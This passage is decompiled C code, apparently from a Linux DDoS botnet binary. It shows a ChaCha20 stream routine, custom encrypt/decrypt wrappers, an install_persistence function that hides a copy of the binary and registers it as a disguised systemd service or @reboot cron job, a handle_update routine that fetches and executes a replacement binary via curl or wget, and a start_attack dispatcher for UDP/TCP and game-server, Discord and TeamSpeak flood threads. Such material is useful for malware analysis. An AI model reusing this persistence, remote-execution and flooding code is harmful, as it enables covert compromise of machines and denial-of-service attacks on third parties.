      auVar103[2] = local_108[1]._3_1_;
      auVar103[3] = 0;
      auVar103._4_11_ = auVar36._4_11_;
      auVar103[0xf] = 0;
      auVar128[1] = 0;
      auVar128[0] = local_108[8]._3_1_;
      auVar26._8_2_ = 0xff;
      auVar26._0_8_ = 0xff00ff00ff00ff;
      auVar26._10_2_ = 0xff;
      auVar26._12_2_ = 0xff;
      auVar26._14_2_ = 0xff;
      auVar103 = auVar103 & auVar26;
      auVar29[0xc] = local_108[0xe]._3_1_;
      auVar29._0_12_ = ZEXT712(0);
      auVar29[0xd] = 0;
      auVar29[0xe] = local_108[0xf]._3_1_;
      auVar31[10] = local_108[0xd]._3_1_;
      auVar31._0_10_ = (unkuint10)0;
      auVar31[0xb] = 0;
      auVar31._12_3_ = auVar29._12_3_;
      auVar33._10_5_ = auVar31._10_5_;
      auVar33._0_10_ = (unkuint10)local_108[0xc]._3_1_ << 0x40;
      auVar35._8_7_ = auVar33._8_7_;
      auVar35._0_8_ = (ulong)local_108[0xb]._3_1_ << 0x30;
      auVar37._6_9_ = auVar35._6_9_;
      auVar37._0_6_ = (uint6)local_108[10]._3_1_ << 0x20;
      auVar128[2] = local_108[9]._3_1_;
      auVar128[3] = 0;
      auVar128._4_11_ = auVar37._4_11_;
      auVar128[0xf] = 0;
      auVar27._8_2_ = 0xff;
      auVar27._0_8_ = 0xff00ff00ff00ff;
      auVar27._10_2_ = 0xff;
      auVar27._12_2_ = 0xff;
      auVar27._14_2_ = 0xff;
      auVar128 = auVar128 & auVar27;
      uVar3 = auVar103._0_2_;
      uVar5 = auVar103._2_2_;
      uVar7 = auVar103._4_2_;
      uVar9 = auVar103._6_2_;
      sVar11 = auVar103._8_2_;
      sVar13 = auVar103._10_2_;
      sVar15 = auVar103._12_2_;
      sVar17 = auVar103._14_2_;
      uVar137 = auVar128._0_2_;
      uVar133 = auVar128._2_2_;
      uVar138 = auVar128._4_2_;
      uVar150 = auVar128._6_2_;
      sVar19 = auVar128._8_2_;
      sVar20 = auVar128._10_2_;
      sVar22 = auVar128._12_2_;
      sVar24 = auVar128._14_2_;
      auVar104._0_2_ = local_108[0]._2_2_;
      uVar77 = local_108[4]._2_2_;
      uVar143 = local_108[6]._2_2_;
      auVar106._0_12_ = ZEXT212(uVar143) << 0x30;
      auVar106._12_2_ = uVar143;
      auVar106._14_2_ = local_108[7]._2_2_;
      auVar105._12_4_ = auVar106._12_4_;
      auVar105._0_10_ = (unkuint10)uVar143 << 0x30;
      auVar105._10_2_ = local_108[5]._2_2_;
      auVar104._8_8_ = (undefined8)(CONCAT64(auVar105._10_6_,CONCAT22(uVar77,uVar143)) >> 0x10);
      auVar104._6_2_ = local_108[3]._2_2_;
      auVar104._4_2_ = local_108[2]._2_2_;
      auVar104._2_2_ = local_108[1]._2_2_;
      auVar129._0_2_ = local_108[8]._2_2_;
      uVar152 = local_108[0xc]._2_2_;
      auVar107._8_2_ = 0xff;
      auVar107._0_8_ = 0xff00ff00ff00ff;
      auVar107._10_2_ = 0xff;
      auVar107._12_2_ = 0xff;
      auVar107._14_2_ = 0xff;
      auVar107 = auVar104 & auVar107;
      uVar144 = local_108[0xe]._2_2_;
      auVar131._0_12_ = ZEXT212(uVar144) << 0x30;
      auVar131._12_2_ = uVar144;
      auVar131._14_2_ = local_108[0xf]._2_2_;
      auVar130._12_4_ = auVar131._12_4_;
      auVar130._0_10_ = (unkuint10)uVar144 << 0x30;
      auVar130._10_2_ = local_108[0xd]._2_2_;
      auVar129._8_8_ = (undefined8)(CONCAT64(auVar130._10_6_,CONCAT22(uVar152,uVar144)) >> 0x10);
      auVar129._6_2_ = local_108[0xb]._2_2_;
      auVar129._4_2_ = local_108[10]._2_2_;
      auVar129._2_2_ = local_108[9]._2_2_;
      auVar132._8_2_ = 0xff;
      auVar132._0_8_ = 0xff00ff00ff00ff;
      auVar132._10_2_ = 0xff;
      auVar132._12_2_ = 0xff;
      auVar132._14_2_ = 0xff;
      auVar132 = auVar129 & auVar132;
      uVar4 = auVar107._0_2_;
      uVar6 = auVar107._2_2_;
      uVar8 = auVar107._4_2_;
      uVar10 = auVar107._6_2_;
      sVar12 = auVar107._8_2_;
      sVar14 = auVar107._10_2_;
      sVar16 = auVar107._12_2_;
      sVar18 = auVar107._14_2_;
      cVar2 = (0 < sVar18) * (sVar18 < 0x100) * auVar107[0xe] - (0xff < sVar18);
      uVar145 = auVar132._0_2_;
      uVar149 = auVar132._2_2_;
      uVar139 = auVar132._4_2_;
      uVar140 = auVar132._6_2_;
      sVar18 = auVar132._8_2_;
      sVar21 = auVar132._10_2_;
      sVar23 = auVar132._12_2_;
      sVar25 = auVar132._14_2_;
      uVar97 = CONCAT11((uVar137 != 0) * (uVar137 < 0x100) * auVar128[0] - (0xff < uVar137),
                        (uVar145 != 0) * (uVar145 < 0x100) * auVar132[0] - (0xff < uVar145));
      uVar98 = CONCAT13((uVar133 != 0) * (uVar133 < 0x100) * auVar128[2] - (0xff < uVar133),
                        CONCAT12((uVar149 != 0) * (uVar149 < 0x100) * auVar132[2] - (0xff < uVar149)
                                 ,uVar97));
      uVar99 = CONCAT15((uVar138 != 0) * (uVar138 < 0x100) * auVar128[4] - (0xff < uVar138),
                        CONCAT14((uVar139 != 0) * (uVar139 < 0x100) * auVar132[4] - (0xff < uVar139)
                                 ,uVar98));
      uVar100 = CONCAT17((uVar150 != 0) * (uVar150 < 0x100) * auVar128[6] - (0xff < uVar150),
                         CONCAT16((uVar140 != 0) * (uVar140 < 0x100) * auVar132[6] -
                                  (0xff < uVar140),uVar99));
      auVar101._0_10_ =
           CONCAT19((0 < sVar19) * (sVar19 < 0x100) * auVar128[8] - (0xff < sVar19),
                    CONCAT18((0 < sVar18) * (sVar18 < 0x100) * auVar132[8] - (0xff < sVar18),uVar100
                            ));
      auVar101[10] = (0 < sVar21) * (sVar21 < 0x100) * auVar132[10] - (0xff < sVar21);
      auVar101[0xb] = (0 < sVar20) * (sVar20 < 0x100) * auVar128[10] - (0xff < sVar20);
      auVar102[0xc] = (0 < sVar23) * (sVar23 < 0x100) * auVar132[0xc] - (0xff < sVar23);
      auVar102._0_12_ = auVar101;
      auVar102[0xd] = (0 < sVar22) * (sVar22 < 0x100) * auVar128[0xc] - (0xff < sVar22);
      auVar108[0xe] = (0 < sVar25) * (sVar25 < 0x100) * auVar132[0xe] - (0xff < sVar25);
      auVar108._0_14_ = auVar102;
      auVar108[0xf] = (0 < sVar24) * (sVar24 < 0x100) * auVar128[0xe] - (0xff < sVar24);
      uStack_6a = CONCAT11((0 < sVar17) * (sVar17 < 0x100) * auVar103[0xe] - (0xff < sVar17),cVar2);
      uVar53 = CONCAT31(CONCAT21(uStack_6a,
                                 (0 < sVar15) * (sVar15 < 0x100) * auVar103[0xc] - (0xff < sVar15)),
                        (0 < sVar16) * (sVar16 < 0x100) * auVar107[0xc] - (0xff < sVar16));
      uVar52 = CONCAT51(CONCAT41(uVar53,(0 < sVar13) * (sVar13 < 0x100) * auVar103[10] -
                                        (0xff < sVar13)),
                        (0 < sVar14) * (sVar14 < 0x100) * auVar107[10] - (0xff < sVar14));
      Var50 = CONCAT72(CONCAT61(uVar52,(0 < sVar11) * (sVar11 < 0x100) * auVar103[8] -
                                       (0xff < sVar11)),
                       CONCAT11((0 < sVar12) * (sVar12 < 0x100) * auVar107[8] - (0xff < sVar12),
                                cVar2));
      Var42 = CONCAT91(CONCAT81((long)((unkuint9)Var50 >> 8),
                                (uVar9 != 0) * (uVar9 < 0x100) * auVar103[6] - (0xff < uVar9)),
                       (uVar10 != 0) * (uVar10 < 0x100) * auVar107[6] - (0xff < uVar10));
      auVar41._2_10_ = Var42;
      auVar41[1] = (uVar7 != 0) * (uVar7 < 0x100) * auVar103[4] - (0xff < uVar7);
      auVar41[0] = (uVar8 != 0) * (uVar8 < 0x100) * auVar107[4] - (0xff < uVar8);
      auVar40._2_12_ = auVar41;
      auVar40[1] = (uVar5 != 0) * (uVar5 < 0x100) * auVar103[2] - (0xff < uVar5);
      auVar40[0] = (uVar6 != 0) * (uVar6 < 0x100) * auVar107[2] - (0xff < uVar6);
      local_88[3] = (uVar3 != 0) * (uVar3 < 0x100) * auVar103[0] - (0xff < uVar3);
      local_88[2] = (uVar4 != 0) * (uVar4 < 0x100) * auVar107[0] - (0xff < uVar4);
      auVar86._0_12_ = local_108._0_12_;
      auVar86._12_2_ = local_108[1]._2_2_;
      auVar86._14_2_ = local_108[5]._2_2_;
      auVar85._12_4_ = auVar86._12_4_;
      auVar85._0_10_ = local_108._0_10_;
      uVar141 = (ushort)local_108[5];
      auVar85._10_2_ = uVar141;
      uVar137 = (ushort)local_108[1];
      auVar84._10_6_ = auVar85._10_6_;
      auVar84._0_8_ = local_108._0_8_;
      auVar84._8_2_ = uVar137;
      auVar43._2_8_ = auVar84._8_8_;
      auVar43._0_2_ = uVar77;
      auVar43._10_6_ = 0;
      auVar91._0_2_ = (ushort)local_108[0];
      auVar83._12_4_ = 0;
      auVar83._0_12_ = SUB1612(auVar43 << 0x30,4);
      auVar83 = auVar83 << 0x20;
      uVar142 = (ushort)local_108[6];
      auVar90._0_12_ = auVar83._0_12_;
      auVar90._12_2_ = uVar77;
      auVar90._14_2_ = uVar143;
      auVar89._12_4_ = auVar90._12_4_;
      auVar89._0_10_ = auVar83._0_10_;
      auVar89._10_2_ = local_108[2]._2_2_;
      auVar88._10_6_ = auVar89._10_6_;
      auVar88._0_8_ = auVar83._0_8_;
      auVar88._8_2_ = auVar104._0_2_;
      auVar44._2_8_ = auVar88._8_8_;
      auVar44._0_2_ = uVar142;
      auVar44._10_6_ = 0;
      auVar87._12_4_ = 0;
      auVar87._0_12_ = SUB1612(auVar44 << 0x30,4);
      auVar87 = auVar87 << 0x20;
      auVar94._0_12_ = auVar87._0_12_;
      auVar94._12_2_ = uVar142;
      auVar94._14_2_ = (ushort)local_108[7];
      auVar93._12_4_ = auVar94._12_4_;
      auVar93._0_10_ = auVar87._0_10_;
      auVar93._10_2_ = uVar141;
      auVar92._10_6_ = auVar93._10_6_;
      auVar92._0_8_ = auVar87._0_8_;
      auVar92._8_2_ = (ushort)local_108[4];
      auVar91._8_8_ = auVar92._8_8_;
      auVar91._6_2_ = (ushort)local_108[3];
      auVar91._4_2_ = (ushort)local_108[2];
      auVar91._2_2_ = uVar137;
      auVar112._0_12_ = local_108._32_12_;
      auVar112._12_2_ = local_108[9]._2_2_;
      auVar112._14_2_ = local_108[0xd]._2_2_;
      auVar111._12_4_ = auVar112._12_4_;
      auVar111._0_10_ = local_108._32_10_;
      uVar149 = (ushort)local_108[0xd];
      auVar111._10_2_ = uVar149;
      uVar145 = (ushort)local_108[9];
      auVar110._10_6_ = auVar111._10_6_;
      auVar110._0_8_ = local_108._32_8_;
      auVar110._8_2_ = uVar145;
      auVar45._2_8_ = auVar110._8_8_;
      auVar45._0_2_ = uVar152;
      auVar45._10_6_ = 0;
      auVar117._0_2_ = (ushort)local_108[8];
      auVar109._12_4_ = 0;
      auVar109._0_12_ = SUB1612(auVar45 << 0x30,4);
      auVar109 = auVar109 << 0x20;
      uVar150 = (ushort)local_108[0xe];
      auVar116._0_12_ = auVar109._0_12_;
      auVar116._12_2_ = uVar152;
      auVar116._14_2_ = uVar144;
      auVar115._12_4_ = auVar116._12_4_;
      auVar115._0_10_ = auVar109._0_10_;
      auVar115._10_2_ = local_108[10]._2_2_;
      auVar114._10_6_ = auVar115._10_6_;
      auVar114._0_8_ = auVar109._0_8_;
      auVar114._8_2_ = auVar129._0_2_;
      auVar46._2_8_ = auVar114._8_8_;
      auVar46._0_2_ = uVar150;
      auVar46._10_6_ = 0;
      auVar113._12_4_ = 0;
      auVar113._0_12_ = SUB1612(auVar46 << 0x30,4);
      auVar113 = auVar113 << 0x20;
      auVar120._0_12_ = auVar113._0_12_;
      auVar120._12_2_ = uVar150;
      auVar120._14_2_ = (ushort)local_108[0xf];
      auVar119._12_4_ = auVar120._12_4_;
      auVar119._0_10_ = auVar113._0_10_;
      auVar119._10_2_ = uVar149;
      auVar118._10_6_ = auVar119._10_6_;
      auVar118._0_8_ = auVar113._0_8_;
      auVar118._8_2_ = (ushort)local_108[0xc];
      auVar117._8_8_ = auVar118._8_8_;
      auVar117._6_2_ = (ushort)local_108[0xb];
      auVar117._4_2_ = (ushort)local_108[10];
      auVar117._2_2_ = uVar145;
      auVar95._8_2_ = 0xff;
      auVar95._0_8_ = 0xff00ff00ff00ff;
      auVar95._10_2_ = 0xff;
      auVar95._12_2_ = 0xff;
      auVar95._14_2_ = 0xff;
      auVar95 = auVar91 & auVar95;
      uVar133 = auVar91._0_2_ >> 8;
      uVar137 = uVar137 >> 8;
      uVar138 = (ushort)local_108[2] >> 8;
      uVar139 = (ushort)local_108[3] >> 8;
      uVar140 = (ushort)local_108[4] >> 8;
      uVar141 = uVar141 >> 8;
      uVar142 = uVar142 >> 8;
      uVar143 = (ushort)local_108[7] >> 8;
      auVar121._8_2_ = 0xff;
      auVar121._0_8_ = 0xff00ff00ff00ff;
      auVar121._10_2_ = 0xff;
      auVar121._12_2_ = 0xff;
      auVar121._14_2_ = 0xff;
      auVar121 = auVar117 & auVar121;
      uVar144 = auVar117._0_2_ >> 8;
      uVar145 = uVar145 >> 8;
      uVar146 = (ushort)local_108[10] >> 8;
      uVar147 = (ushort)local_108[0xb] >> 8;
      uVar148 = (ushort)local_108[0xc] >> 8;
      uVar149 = uVar149 >> 8;
      uVar150 = uVar150 >> 8;
      uVar151 = (ushort)local_108[0xf] >> 8;
      uVar3 = auVar95._0_2_;
      uVar4 = auVar95._2_2_;
      uVar5 = auVar95._4_2_;
      uVar6 = auVar95._6_2_;
      sVar11 = auVar95._8_2_;
      sVar12 = auVar95._10_2_;
      sVar13 = auVar95._12_2_;
      sVar14 = auVar95._14_2_;
      cVar2 = (0 < sVar14) * (sVar14 < 0x100) * auVar95[0xe] - (0xff < sVar14);
      uVar7 = auVar121._0_2_;
      uVar8 = auVar121._2_2_;
      uVar9 = auVar121._4_2_;
      uVar10 = auVar121._6_2_;
      sVar14 = auVar121._8_2_;
      sVar15 = auVar121._10_2_;
      sVar16 = auVar121._12_2_;
      sVar17 = auVar121._14_2_;
      uStack_6c = CONCAT11((uVar143 != 0) * (uVar143 < 0x100) * local_108[7]._1_1_ -
                           (0xff < uVar143),cVar2);
      uVar55 = CONCAT31(CONCAT21(uStack_6c,
                                 (uVar142 != 0) * (uVar142 < 0x100) * local_108[6]._1_1_ -
                                 (0xff < uVar142)),
                        (0 < sVar13) * (sVar13 < 0x100) * auVar95[0xc] - (0xff < sVar13));
      uVar54 = CONCAT51(CONCAT41(uVar55,(uVar141 != 0) * (uVar141 < 0x100) * local_108[5]._1_1_ -
                                        (0xff < uVar141)),
                        (0 < sVar12) * (sVar12 < 0x100) * auVar95[10] - (0xff < sVar12));
      Var51 = CONCAT72(CONCAT61(uVar54,(uVar140 != 0) * (uVar140 < 0x100) * local_108[4]._1_1_ -
                                       (0xff < uVar140)),
                       CONCAT11((0 < sVar11) * (sVar11 < 0x100) * auVar95[8] - (0xff < sVar11),cVar2
                               ));
      Var49 = CONCAT91(CONCAT81((long)((unkuint9)Var51 >> 8),
                                (uVar139 != 0) * (uVar139 < 0x100) * local_108[3]._1_1_ -
                                (0xff < uVar139)),
                       (uVar6 != 0) * (uVar6 < 0x100) * auVar95[6] - (0xff < uVar6));
      auVar48._2_10_ = Var49;
      auVar48[1] = (uVar138 != 0) * (uVar138 < 0x100) * local_108[2]._1_1_ - (0xff < uVar138);
      auVar48[0] = (uVar5 != 0) * (uVar5 < 0x100) * auVar95[4] - (0xff < uVar5);
      auVar47._2_12_ = auVar48;
      auVar47[1] = (uVar137 != 0) * (uVar137 < 0x100) * local_108[1]._1_1_ - (0xff < uVar137);
      auVar47[0] = (uVar4 != 0) * (uVar4 < 0x100) * auVar95[2] - (0xff < uVar4);
      auVar122._0_2_ =
           CONCAT11((uVar133 != 0) * (uVar133 < 0x100) * local_108[0]._1_1_ - (0xff < uVar133),
                    (uVar3 != 0) * (uVar3 < 0x100) * auVar95[0] - (0xff < uVar3));
      auVar122._2_14_ = auVar47;
      uVar77 = CONCAT11((uVar144 != 0) * (uVar144 < 0x100) * local_108[8]._1_1_ - (0xff < uVar144),
                        (uVar7 != 0) * (uVar7 < 0x100) * auVar121[0] - (0xff < uVar7));
      uVar78 = CONCAT13((uVar145 != 0) * (uVar145 < 0x100) * local_108[9]._1_1_ - (0xff < uVar145),
                        CONCAT12((uVar8 != 0) * (uVar8 < 0x100) * auVar121[2] - (0xff < uVar8),
                                 uVar77));
      uVar79 = CONCAT15((uVar146 != 0) * (uVar146 < 0x100) * local_108[10]._1_1_ - (0xff < uVar146),
                        CONCAT14((uVar9 != 0) * (uVar9 < 0x100) * auVar121[4] - (0xff < uVar9),
                                 uVar78));
      uVar80 = CONCAT17((uVar147 != 0) * (uVar147 < 0x100) * local_108[0xb]._1_1_ - (0xff < uVar147)
                        ,CONCAT16((uVar10 != 0) * (uVar10 < 0x100) * auVar121[6] - (0xff < uVar10),
                                  uVar79));
      auVar81._0_10_ =
           CONCAT19((uVar148 != 0) * (uVar148 < 0x100) * local_108[0xc]._1_1_ - (0xff < uVar148),
                    CONCAT18((0 < sVar14) * (sVar14 < 0x100) * auVar121[8] - (0xff < sVar14),uVar80)
                   );
      auVar81[10] = (0 < sVar15) * (sVar15 < 0x100) * auVar121[10] - (0xff < sVar15);
      auVar81[0xb] = (uVar149 != 0) * (uVar149 < 0x100) * local_108[0xd]._1_1_ - (0xff < uVar149);
      auVar82[0xc] = (0 < sVar16) * (sVar16 < 0x100) * auVar121[0xc] - (0xff < sVar16);
      auVar82._0_12_ = auVar81;
      auVar82[0xd] = (uVar150 != 0) * (uVar150 < 0x100) * local_108[0xe]._1_1_ - (0xff < uVar150);
      auVar96[0xe] = (0 < sVar17) * (sVar17 < 0x100) * auVar121[0xe] - (0xff < sVar17);
      auVar96._0_14_ = auVar82;
      auVar96[0xf] = (uVar151 != 0) * (uVar151 < 0x100) * local_108[0xf]._1_1_ - (0xff < uVar151);
      local_78 = (short)((unkuint9)Var51 >> 8);
      uStack_76 = (short)((unkuint9)Var50 >> 8);
      uStack_74 = (short)uVar54;
      uStack_72 = (short)uVar52;
      uStack_70 = (short)uVar55;
      uStack_6e = (short)uVar53;
      auVar136._0_12_ = auVar122._0_12_;
      auVar136._12_2_ = (short)Var49;
      auVar136._14_2_ = (short)Var42;
      auVar135._12_4_ = auVar136._12_4_;
      auVar135._0_10_ = auVar122._0_10_;
      auVar135._10_2_ = auVar41._0_2_;
      auVar134._10_6_ = auVar135._10_6_;
      auVar134._0_8_ = auVar122._0_8_;
      auVar134._8_2_ = auVar48._0_2_;
      local_88._8_8_ = auVar134._8_8_;
      local_88._6_2_ = auVar40._0_2_;
      local_88._4_2_ = auVar47._0_2_;
      local_88._0_2_ = auVar122._0_2_;
      auVar127._12_2_ = (short)((ulong)uVar80 >> 0x30);
      auVar127._0_12_ = auVar81;
      auVar127._14_2_ = (short)((ulong)uVar100 >> 0x30);
      auVar126._12_4_ = auVar127._12_4_;
      auVar126._10_2_ = (short)((uint6)uVar99 >> 0x20);
      auVar126._0_10_ = auVar81._0_10_;
      auVar125._10_6_ = auVar126._10_6_;
      auVar125._8_2_ = (short)((uint6)uVar79 >> 0x20);
      auVar125._0_8_ = uVar80;
      auVar124._8_8_ = auVar125._8_8_;
      auVar124._6_2_ = (short)((uint)uVar98 >> 0x10);
      auVar124._0_6_ = uVar79;
      auVar123._6_10_ = auVar124._6_10_;
      auVar123._4_2_ = (short)((uint)uVar78 >> 0x10);
      auVar123._0_4_ = uVar78;
      local_68._4_12_ = auVar123._4_12_;
      local_68._2_2_ = uVar97;
      local_68._0_2_ = uVar77;
      local_58 = (short)((unkuint10)auVar81._0_10_ >> 0x40);
      uStack_56 = (short)((unkuint10)auVar101._0_10_ >> 0x40);
      uStack_54 = auVar81._10_2_;
      uStack_52 = auVar101._10_2_;
      uStack_50 = auVar82._12_2_;
      uStack_4e = auVar102._12_2_;
      uStack_4c = auVar96._14_2_;
      uStack_4a = auVar108._14_2_;
      if (param_2 != local_170) {
        uVar65 = param_2 - local_170;
        if (0x40 < uVar65) {
          uVar65 = 0x40;
        }
        if (uVar65 - 1 < 0xf) {
          uVar62 = 0;
        }
        else {
          puVar73 = (ulong *)local_88;
          uVar62 = uVar65 & 0xfffffffffffffff0;
          puVar67 = local_160;
          do {
            uVar38 = *puVar73;
            uVar39 = puVar73[1];
            puVar68 = puVar67 + 2;
            puVar73 = puVar73 + 2;
            *puVar67 = *puVar67 ^ uVar38;
            puVar67[1] = puVar67[1] ^ uVar39;
            puVar67 = puVar68;
          } while ((ulong *)((long)local_160 + uVar62) != puVar68);
          if (uVar65 == uVar62) goto LAB_00103e91;
        }
        do {
          *(byte *)((long)local_160 + uVar62) =
               *(byte *)((long)local_160 + uVar62) ^ local_88[uVar62];
          uVar62 = uVar62 + 1;
        } while (uVar62 < uVar65);
      }
LAB_00103e91:
      local_170 = local_170 + 0x40;
      local_154 = local_154 + 1;
      local_160 = local_160 + 8;
    } while (local_170 < param_2);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    local_148 = auVar57;
    auStack_140 = auVar58;
    uStack_114 = uVar1;
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}


// ---------------------------------------------------------
// Function: custom_secure_encrypt @ 00103ef0
// ---------------------------------------------------------

void custom_secure_encrypt(long param_1,long param_2,long param_3)

{
  long lVar1;
  
  chacha20_encrypt_stream();
  if (param_2 != 0) {
    lVar1 = 0;
    do {
      *(byte *)(param_1 + lVar1) =
           (*(byte *)(param_1 + lVar1) ^
           *(char *)(param_3 + (ulong)((uint)lVar1 & 0x1f)) + (char)lVar1) + (char)lVar1 * '\x03';
      lVar1 = lVar1 + 1;
    } while (param_2 != lVar1);
  }
  return;
}


// ---------------------------------------------------------
// Function: custom_secure_decrypt @ 00103f70
// ---------------------------------------------------------

void custom_secure_decrypt(long param_1,long param_2,long param_3,undefined8 param_4)

{
  long lVar1;
  
  if (param_2 != 0) {
    lVar1 = 0;
    do {
      *(char *)(param_1 + lVar1) =
           *(char *)(param_3 + (ulong)((uint)lVar1 & 0x1f)) + (char)lVar1 ^
           *(char *)(param_1 + lVar1) + (char)lVar1 * -3;
      lVar1 = lVar1 + 1;
    } while (param_2 != lVar1);
  }
  chacha20_encrypt_stream(param_1,param_2,param_3,param_4,1);
  return;
}


// ---------------------------------------------------------
// Function: install_persistence @ 00103fc0
// ---------------------------------------------------------

void install_persistence(void)

{
  bool bVar1;
  int iVar2;
  __uid_t _Var3;
  ssize_t sVar4;
  FILE *pFVar5;
  char *pcVar6;
  FILE *__s;
  size_t __n;
  long in_FS_OFFSET;
  char acStack_eb8 [512];
  char local_cb8 [1024];
  char local_8b8 [1024];
  char local_4b8 [1160];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  sVar4 = readlink("/proc/self/exe",local_cb8,0x3ff);
  if (-1 < sVar4) {
    local_cb8[sVar4] = '\0';
    mkdir("/usr/local/lib/.sys-cache",0x1ed);
    snprintf(local_4b8,0x47e,"%s/system-net-d","/usr/local/lib/.sys-cache");
    iVar2 = strcmp(local_cb8,local_4b8);
    if (iVar2 != 0) {
      pFVar5 = fopen(local_cb8,"rb");
      __s = fopen(local_4b8,"wb");
      if ((pFVar5 != (FILE *)0x0) && (__s != (FILE *)0x0)) {
        while (__n = fread_unlocked(local_8b8,1,0x400,pFVar5), __n != 0) {
          fwrite(local_8b8,1,__n,__s);
        }
        fclose(pFVar5);
        fclose(__s);
        chmod(local_4b8,0x1ed);
      }
    }
    _Var3 = getuid();
    if (_Var3 == 0) {
      pFVar5 = fopen("/etc/systemd/system/system-net-d.service","w");
      if (pFVar5 != (FILE *)0x0) {
        fprintf(pFVar5,
                "[Unit]\nDescription=System Network Cache Daemon\nAfter=network.target\n\n[Service]\nExecStart=%s\nRestart=always\nRestartSec=5\n\n[Install]\nWantedBy=multi-user.target\n"
                ,local_4b8);
        fclose(pFVar5);
        system("systemctl daemon-reload >/dev/null 2>&1");
        system("systemctl enable system-net-d.service >/dev/null 2>&1");
        system("systemctl start system-net-d.service >/dev/null 2>&1");
      }
    }
    else {
      bVar1 = false;
      snprintf(acStack_eb8,0x200,"@reboot %s >/dev/null 2>&1\n",local_4b8);
      pFVar5 = popen("crontab -l 2>/dev/null","r");
      if (pFVar5 != (FILE *)0x0) {
        while (pcVar6 = fgets_unlocked(local_8b8,0x200,pFVar5), pcVar6 != (char *)0x0) {
          pcVar6 = strstr(local_8b8,local_4b8);
          bVar1 = (bool)(bVar1 | pcVar6 != (char *)0x0);
        }
        pclose(pFVar5);
        if (bVar1) goto LAB_00104100;
      }
      snprintf(local_8b8,0x400,"(crontab -l 2>/dev/null; echo \"%s\") | crontab -",acStack_eb8);
      system(local_8b8);
    }
  }
LAB_00104100:
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}


// ---------------------------------------------------------
// Function: handle_update @ 00104270
// ---------------------------------------------------------

void handle_update(undefined8 param_1)

{
  int iVar1;
  ssize_t sVar2;
  long in_FS_OFFSET;
  char local_c28 [1024];
  char local_828 [2056];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  sVar2 = readlink("/proc/self/exe",local_c28,0x3ff);
  if (-1 < sVar2) {
    local_c28[sVar2] = '\0';
    snprintf(local_828,0x800,"curl -s -o %s %s || wget -q -O %s %s",local_c28,param_1,local_c28,
             param_1);
    iVar1 = system(local_828);
    if (iVar1 == 0) {
      chmod(local_c28,0x1ed);
      execl(local_c28,local_c28,0);
    }
  }
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: start_attack @ 00104340
// ---------------------------------------------------------

void start_attack(undefined4 param_1,char *param_2,char *param_3,undefined2 param_4,
                 undefined4 param_5)

{
  undefined8 uVar1;
  int iVar2;
  undefined8 *__arg;
  pthread_t *__newthread;
  pthread_t *ppVar3;
  code *__start_routine;
  
  pthread_mutex_lock((pthread_mutex_t *)attack_lock);
  attack_running = 0;
  current_attack_id = param_1;
  pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
  usleep(50000);
  active_job._0_4_ = param_1;
  strncpy(active_job + 4,param_2,0x1f);
  strncpy(active_job + 0x24,param_3,0x7f);
  active_job._164_2_ = param_4;
  active_job._168_4_ = param_5;
  pthread_mutex_lock((pthread_mutex_t *)attack_lock);
  attack_running = 1;
  pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
  iVar2 = strcmp(param_2,"fivem");
  if (iVar2 == 0) {
    __start_routine = fivem_flood_thread;
  }
  else {
    iVar2 = strcmp(param_2,"udp");
    if (iVar2 == 0) {
      __start_routine = udp_flood_thread;
    }
    else {
      iVar2 = strcmp(param_2,"udpbypass");
      if (iVar2 == 0) {
        __start_routine = udpbypass_thread;
      }
      else {
        iVar2 = strcmp(param_2,"tcp");
        if (iVar2 == 0) {
          __start_routine = tcp_flood_thread;
        }
        else {
          iVar2 = strcmp(param_2,"tcpbypass");
          if (iVar2 == 0) {
            __start_routine = tcpbypass_thread;
          }
          else {
            iVar2 = strcmp(param_2,"priv-flood");
            if (iVar2 == 0) {
              __start_routine = priv_flood_thread;
            }
            else {
              iVar2 = strcmp(param_2,"pps-flood");
              if (iVar2 == 0) {
                __start_routine = pps_flood_thread;
              }
              else {
                iVar2 = strcmp(param_2,"roblox");
                if (iVar2 == 0) {
                  __start_routine = roblox_flood_thread;
                }
                else {
                  iVar2 = strcmp(param_2,"fortnite");
                  if (iVar2 == 0) {
                    __start_routine = fortnite_flood_thread;
                  }
                  else {
                    iVar2 = strcmp(param_2,"discord");
                    if (iVar2 == 0) {
                      __start_routine = discord_flood_thread;
                    }
                    else {
                      iVar2 = strcmp(param_2,"ts3");
                      if (iVar2 == 0) {
                        __start_routine = ts3_flood_thread;
                      }
                      else {
                        iVar2 = strcmp(param_2,"raknet");
                        if (iVar2 == 0) {
                          __start_routine = raknet_flood_thread;
                        }
                        else {
                          iVar2 = strcmp(param_2,"rust");
                          if (iVar2 == 0) {
                            __start_routine = rust_flood_thread;
                          }
                          else {
                            iVar2 = strcmp(param_2,"mix-flood");
                            if (iVar2 != 0) {
                              return;
                            }
                            __start_routine = mix_flood_thread;
                          }
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
  __newthread = (pthread_t *)worker_threads;
  do {
    __arg = (undefined8 *)malloc(0xac);
    uVar1 = active_job._8_8_;
    ppVar3 = __newthread + 1;
    *__arg = CONCAT44(active_job._4_4_,active_job._0_4_);
    __arg[1] = uVar1;
    uVar1 = active_job._24_8_;
    __arg[2] = active_job._16_8_;
    __arg[3] = uVar1;
    uVar1 = active_job._40_8_;
    __arg[4] = active_job._32_8_;
    __arg[5] = uVar1;
    uVar1 = active_job._56_8_;
    __arg[6] = active_job._48_8_;
    __arg[7] = uVar1;
    uVar1 = active_job._72_8_;
    __arg[8] = active_job._64_8_;
    __arg[9] = uVar1;
    uVar1 = active_job._88_8_;
    __arg[10] = active_job._80_8_;
    __arg[0xb] = uVar1;
    uVar1 = active_job._104_8_;
    __arg[0xc] = active_job._96_8_;
    __arg[0xd] = uVar1;
    uVar1 = active_job._120_8_;
    __arg[0xe] = active_job._112_8_;
    __arg[0xf] = uVar1;
    uVar1 = active_job._136_8_;
    __arg[0x10] = active_job._128_8_;
    __arg[0x11] = uVar1;
